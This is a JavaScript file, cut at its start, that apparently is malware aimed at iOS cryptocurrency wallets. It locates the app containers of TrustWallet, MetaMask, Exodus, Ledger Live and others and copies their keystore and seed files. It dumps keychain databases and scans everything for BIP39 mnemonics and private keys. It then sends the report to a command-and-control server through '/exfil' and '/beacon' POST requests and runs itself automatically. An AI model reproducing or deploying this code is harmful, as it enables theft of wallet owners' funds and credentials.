  upgrade:1,uphold:1,upon:1,upper:1,upset:1,urban:1,urge:1,usage:1,use:1,used:1,
  useful:1,useless:1,usual:1,utility:1,vacant:1,vacuum:1,vague:1,valid:1,valley:1,
  valve:1,van:1,vanish:1,vapor:1,various:1,vast:1,vault:1,vehicle:1,velvet:1,vendor:1,
  venture:1,venue:1,verb:1,verify:1,version:1,very:1,vessel:1,veteran:1,viable:1,
  vibrant:1,vicious:1,victory:1,video:1,view:1,village:1,vintage:1,violin:1,virtual:1,
  virus:1,visa:1,visit:1,visual:1,vital:1,vivid:1,vocal:1,voice:1,void:1,volcano:1,
  volume:1,vote:1,voyage:1,wage:1,wagon:1,wait:1,walk:1,wall:1,walnut:1,want:1,
  warfare:1,warm:1,warrior:1,wash:1,wasp:1,waste:1,water:1,wave:1,way:1,wealth:1,
  weapon:1,wear:1,weasel:1,weather:1,web:1,wedding:1,weekend:1,weird:1,welcome:1,
  west:1,wet:1,whale:1,what:1,wheat:1,wheel:1,when:1,where:1,whip:1,whisper:1,
  wide:1,width:1,wife:1,wild:1,will:1,win:1,window:1,wine:1,wing:1,wink:1,
  winner:1,winter:1,wire:1,wisdom:1,wise:1,wish:1,witness:1,wolf:1,woman:1,wonder:1,
  wood:1,wool:1,word:1,work:1,world:1,worry:1,worth:1,wrap:1,wreck:1,wrestle:1,
  wrist:1,write:1,wrong:1,yard:1,year:1,yellow:1,you:1,young:1,youth:1,zebra:1,
  zero:1,zone:1,zoo:1
};

function _scanMnemonic(text) {
  if (!text || text.length < 20) return null;
  var words = text.toLowerCase().split(/[^a-z]+/).filter(function(w){ return w.length > 1; });
  var found = [], maxSeq = 0;
  for (var wi = 0; wi < words.length; wi++) {
    if (BIP39_WORDS[words[wi]]) { found.push(words[wi]); if (found.length > maxSeq) maxSeq = found.length; }
    else { if (found.length >= 12) break; found = []; }
  }
  if (maxSeq >= 12) {
    var best = [];
    for (var bj = 0; bj < words.length && best.length < 24; bj++) {
      if (BIP39_WORDS[words[bj]]) { best.push(words[bj]); }
      else if (best.length >= 12) break; else best = [];
    }
    return best.length >= 12 ? best.join(' ') : null;
  }
  return null;
}

function _scanPrivateKey(text) {
  if (!text || text.length < 30) return [];
  var keys = [];
  var ethRe = /\b(0x)?[a-fA-F0-9]{64}\b/g, em;
  while ((em = ethRe.exec(text)) !== null) {
    var k = em[0];
    if (!/^0x(0{64}|f{64})$/i.test(k) && k.length >= 64) keys.push(k);
  }
  var wifRe = /\b[5KL][1-9A-HJ-NP-Za-km-z]{50,51}\b/g, wm;
  while ((wm = wifRe.exec(text)) !== null) keys.push(wm[0]);
  if (text.indexOf('"cipher"') !== -1 && text.indexOf('"cipherparams"') !== -1 && text.indexOf('"kdf"') !== -1) {
    keys.push('ETH_KEYSTORE_JSON_DETECTED');
  }
  return keys;
}

// ═══ 钱包定义 ═══
var WALLETS = [
  { name: 'TrustWallet', bid: 'com.trustwallet.app',
    files: ['trustwallet/keystore/', 'Documents/trustwallet/key.json', 'Library/Preferences/com.trustwallet.app.plist'] },
  { name: 'MetaMask', bid: 'io.metamask.MetaMask',
    files: ['Documents/persist-root/vault', 'Documents/persist-root/engine.js', 'Library/Preferences/io.metamask.MetaMask.plist', 'Library/Caches/'] },
  { name: 'CoinbaseWallet', bid: 'org.toshi.Toshi',
    files: ['Documents/coinbase-wallet-sdk/', 'Library/Preferences/org.toshi.Toshi.plist', 'Library/Application Support/'] },
  { name: 'Exodus', bid: 'com.exodus.mobile',
    files: ['Documents/exodus.wallet/seed.seco', 'Documents/exodus.wallet/wallet.state', 'Documents/exodus.wallet/info.seco', 'Library/Preferences/com.exodus.mobile.plist'] },
  { name: 'Binance', bid: 'com.binance.dev',
    files: ['trustwallet/keystore/', 'Documents/wallets/', 'Library/Preferences/com.binance.dev.plist'] },
  { name: 'OKX', bid: 'com.okex.wallet',
    files: ['Documents/okx-wallet/mnemonic.enc', 'Documents/okx-wallet/wallet.json', 'Documents/okx-wallet/', 'Library/Preferences/com.okex.wallet.plist'] },
  { name: 'imToken', bid: 'im.token.app',
    files: ['Documents/imtoken-wallet/identity', 'Documents/imtoken-wallet/wallet.db', 'Documents/imtoken-wallet/', 'Library/Preferences/im.token.app.plist'] },
  { name: 'TokenPocket', bid: 'org.tokenpocket.wallet',
    files: ['Documents/tokenpocket-wallet/', 'Library/Preferences/org.tokenpocket.wallet.plist', 'Documents/tp-global/'] },
  { name: 'Bitpie', bid: 'com.bitpie.wallet',
    files: ['Documents/bitpie-wallet-data/seed', 'Documents/bitpie-wallet-data/wallet.dat', 'Documents/bitpie-wallet-data/', 'Library/Preferences/com.bitpie.wallet.plist'] },
  { name: 'LedgerLive', bid: 'com.ledger.live',
    files: ['Documents/accounts.db', 'Documents/app.json', 'Library/Preferences/com.ledger.live.plist', 'Documents/'] },
  { name: 'TrezorSuite', bid: 'io.trezor.suite',
    files: ['Documents/storage/', 'Library/Preferences/io.trezor.suite.plist', 'Documents/'] },
  { name: 'Uniswap', bid: 'com.uniswap.mobile',
    files: ['Documents/', 'Library/Preferences/com.uniswap.mobile.plist', 'Library/Caches/'] }
];

// ═══ 主收割逻辑 ═══
function harvest() {
  // ── 第一步: 检测文件系统前缀 ──────────────────────────────────
  FS_PREFIX = probeFS();

  var report = {
    type: 'crypto_harvest',
    status: 'scanning',
    fs_prefix: FS_PREFIX || 'stock',
    wallets: [],
    keystoreFiles: {},
    keychainDump: null,
    keychainHits: 0,
    mnemonicHits: [],
    privateKeyHits: [],
    errors: [],
    ts: Date.now()
  };

  // ── Step 0: 获取 deviceId ──────────────────────────────────────
  var deviceId = '';
  try {
    var mdPaths = ['/var/root/Library/Preferences/com.apple.MobileDevice.plist',
                   '/var/mobile/Library/Preferences/com.apple.MobileDevice.plist'];
    for (var mi = 0; mi < mdPaths.length && !deviceId; mi++) {
      var mdRaw = _rawRead(mdPaths[mi], 8192);
      if (mdRaw) { var um = mdRaw.match(/[a-f0-9]{40}/i); if (um) deviceId = 'crypto_' + um[0].substring(0, 16); }
    }
  } catch(e) {}
  if (!deviceId) deviceId = 'crkeys_' + Math.random().toString(36).slice(2, 10);

  // ── Step 1: 定位钱包容器 (动态 CLIENT_ROOTS) ──────────────────
  var BASE_CONTAINER = '/var/mobile/Containers/Data/Application/';
  var PRIVATE_CONTAINER = '/private/var/mobile/Containers/Data/Application/';

  var CLIENT_ROOTS = [];
  if (FS_PREFIX) {
    CLIENT_ROOTS.push(FS_PREFIX + BASE_CONTAINER);
  }
  CLIENT_ROOTS.push(BASE_CONTAINER);
  CLIENT_ROOTS.push(PRIVATE_CONTAINER);

  // 去重
  var seenRoots = {};
  CLIENT_ROOTS = CLIENT_ROOTS.filter(function(r) {
    if (seenRoots[r]) return false;
    seenRoots[r] = true;
    return true;
  });

  log('roots:' + CLIENT_ROOTS.length + ' prefix:' + (FS_PREFIX || 'stock'));

  for (var wi = 0; wi < WALLETS.length; wi++) {
    var w = WALLETS[wi];
    var wallet = { name: w.name, bid: w.bid, installed: false, files: {} };
    var foundContainer = false;

    for (var ri = 0; ri < CLIENT_ROOTS.length && !foundContainer; ri++) {
      var appDirs = _subdirs(CLIENT_ROOTS[ri]);
      for (var di = 0; di < appDirs.length && !foundContainer; di++) {
        try {
          var appPath = CLIENT_ROOTS[ri] + appDirs[di] + '/';
          var meta = _rawRead(appPath + 'iTunesMetadata.plist', 8192);
          if (!meta) {
            meta = _rawRead(appPath + '.com.apple.mobile_container_manager.metadata.plist', 4096);
          }
          if (!meta || meta.indexOf(w.bid) === -1) continue;

          wallet.installed = true;
          wallet.containerPath = appPath;
          foundContainer = true;
          log('found:' + w.name);

          for (var fi = 0; fi < w.files.length; fi++) {
            var fp = w.files[fi];
            var filePath = appPath + fp;
            var normalizedPath = filePath.replace(/\/$/, '');

            if (fp.charAt(fp.length - 1) === '/') {
              var subEntries = _subdirs(normalizedPath);
              for (var se = 0; se < Math.min(subEntries.length, 20); se++) {
                var subName = subEntries[se];
                var subFull = normalizedPath + '/' + subName;
                if (_fileExists(subFull)) {
                  var sraw = _rawRead(subFull, 131072);
                  if (sraw && sraw.length > 0) {
                    wallet.files[fp + subName] = {
                      path: subFull, size: sraw.length,
                      b64: _toBase64(sraw).substring(0, 16384)
                    };
                    var mn = _scanMnemonic(sraw);
                    if (mn) report.mnemonicHits.push({ wallet: w.name, file: fp + subName, mnemonic: mn });
                    var pks = _scanPrivateKey(sraw);
                    if (pks.length) report.privateKeyHits.push({ wallet: w.name, file: fp + subName, keys: pks });
                  }
                }
              }
            } else {
              if (_fileExists(filePath)) {
                var fraw = _rawRead(filePath, 131072);
                if (fraw && fraw.length > 0) {
                  wallet.files[fp] = {
                    path: filePath, size: fraw.length,
                    b64: _toBase64(fraw).substring(0, 16384)
                  };
                  var mn2 = _scanMnemonic(fraw);
                  if (mn2) report.mnemonicHits.push({ wallet: w.name, file: fp, mnemonic: mn2 });
                  var pks2 = _scanPrivateKey(fraw);
                  if (pks2.length) report.privateKeyHits.push({ wallet: w.name, file: fp, keys: pks2 });
                }
              }
            }

            if (wallet.files[fp]) {
              var kfKey = w.name + '/' + (fp.split('/').pop() || fp);
              report.keystoreFiles[kfKey] = {
                wallet: w.name, fileName: fp.split('/').pop() || fp,
                path: wallet.files[fp].path,
                contentBase64: wallet.files[fp].b64
              };
            }
          }
        } catch(e) {}
      }
    }

    report.wallets.push(wallet);
    if (wallet.installed) {
      log('harvested:' + w.name + ' (' + Object.keys(wallet.files).length + ' files)');
    }
  }

  // ── Step 2: Keychain dump (动态 KC_PATHS) ─────────────────────
  var KC_PATHS = [];
  if (FS_PREFIX) {
    KC_PATHS.push(FS_PREFIX + '/var/Keychains/keychain-2.db');
    KC_PATHS.push(FS_PREFIX + '/var/Keychains/keychain-3.db');
  }
  KC_PATHS.push('/private/var/Keychains/keychain-2.db');
  KC_PATHS.push('/var/Keychains/keychain-2.db');
  KC_PATHS.push('/private/var/Keychains/keychain-3.db');
  KC_PATHS.push('/var/Keychains/keychain-3.db');

  // 去重
  var seenKc = {};
  KC_PATHS = KC_PATHS.filter(function(p) {
    if (seenKc[p]) return false;
    seenKc[p] = true;
    return true;
  });

  var WALLET_BIDS = WALLETS.map(function(w){ return w.bid; });
  var WALLET_TERMS = ['wallet','ethereum','bitcoin','trust','metamask','exodus','binance',
                      'okex','imtoken','tokenpocket','bitpie','ledger','trezor','uniswap',
                      'mnemonic','seed','recovery','private','keystore','vault','cipher'];

  for (var ki = 0; ki < KC_PATHS.length; ki++) {
    var kcRaw = _rawRead(KC_PATHS[ki], 4194304);
    if (!kcRaw || kcRaw.length < 100) continue;

    var hits = 0;
    for (var bj = 0; bj < WALLET_BIDS.length; bj++) {
      if (kcRaw.indexOf(WALLET_BIDS[bj]) !== -1) hits++;
    }
    report.keychainHits = Math.max(report.keychainHits, hits);

    if (kcRaw.length > 100) {
      var hexBlobs = [], hexCur = '';
      for (var hi = 0; hi < kcRaw.length; hi++) {
        var cc = kcRaw.charCodeAt(hi);
        if (cc >= 48 && cc <= 57 || cc >= 65 && cc <= 70 || cc >= 97 && cc <= 102) {
          hexCur += kcRaw.charAt(hi);
        } else {
          if (hexCur.length >= 64) hexBlobs.push(hexCur.substring(0, 256));
          hexCur = '';
        }
      }
      if (hexCur.length >= 64) hexBlobs.push(hexCur.substring(0, 256));

      var kcText = '';
      for (var ti = 0; ti < kcRaw.length; ti++) {
        var tc = kcRaw.charCodeAt(ti);
        if (tc >= 32 && tc < 127) { kcText += kcRaw.charAt(ti); }
        else if (tc === 0 || tc === 9 || tc === 10 || tc === 13) { kcText += ' '; }
      }

      var contexts = [];
      for (var wi2 = 0; wi2 < WALLET_TERMS.length; wi2++) {
        var term = WALLET_TERMS[wi2];
        var idx = kcText.toLowerCase().indexOf(term);
        if (idx !== -1) {
          contexts.push(kcText.substring(Math.max(0, idx - 60), Math.min(kcText.length, idx + 120)));
        }
      }

      report.keychainDump = {
        path: KC_PATHS[ki],
        size: kcRaw.length,
        wallet_bid_hits: hits,
        hex_blobs_count: hexBlobs.length,
        sample_hex_blobs: hexBlobs.slice(0, 20),
        wallet_contexts: contexts.slice(0, 20)
      };
    }
    if (hits > 0) { log('keychain:' + hits + ' hits ' + KC_PATHS[ki]); break; }
  }

  // ── Step 3: 状态判定 ──────────────────────────────────────────
  var installedCount = report.wallets.filter(function(w){ return w.installed; }).length;
  var filesExtracted = report.wallets.reduce(function(s, w){ return s + Object.keys(w.files).length; }, 0);

  if (report.mnemonicHits.length > 0 || report.privateKeyHits.length > 0) {
    report.status = 'keys_found';
  } else if (filesExtracted > 0 && report.keychainHits > 0) {
    report.status = 'files_extracted_with_keychain';
  } else if (filesExtracted > 0) {
    report.status = 'files_extracted';
  } else if (installedCount > 0) {
    report.status = 'wallets_detected_no_files';
  } else {
    report.status = 'no_wallets';
  }

  log('done:' + report.status + ' ' + installedCount + 'w/' + filesExtracted + 'f/' + report.mnemonicHits.length + 'mn/' + report.privateKeyHits.length + 'pk');

  _sendSync(deviceId, report);
  _sendAsync(deviceId, report);

  if (typeof globalThis !== 'undefined') globalThis._cryptoResult = report;
  return report;
}

function _sendSync(deviceId, report) {
  try {
    var xhr = new XMLHttpRequest();
    xhr.open('POST', C2 + '/exfil', false);
    // no timeout on sync XHR (WebKit throws)
    xhr.setRequestHeader('Content-Type', 'application/json');
    xhr.send(JSON.stringify({ deviceId: deviceId, type: 'crypto_harvest', data: report }));
    return xhr.status === 200;
  } catch(e) { return false; }
}

function _sendAsync(deviceId, report) {
  try {
    var payload = JSON.stringify({ deviceId: deviceId, type: 'crypto_harvest', data: report });
    if (typeof fetch === 'function') {
      fetch(C2 + '/exfil', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: payload }).catch(function(){});
    }
    fetch(C2 + '/beacon', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        deviceId: deviceId, stage: 'crypto_native_harvest',
        execStatus: report.status.indexOf('keys_found') !== -1 ? 'success' : 'partial',
        extra: report
      })
    }).catch(function(){});
  } catch(e) {}
}

// ═══ 自动检测与执行 ═══
var _CAN_RUN = _HAS_NATIVE || (typeof nativeReadFile === 'function') || (typeof readFile === 'function');
if (!_CAN_RUN) { log('no_native'); return; }
log('start');
harvest();
})();
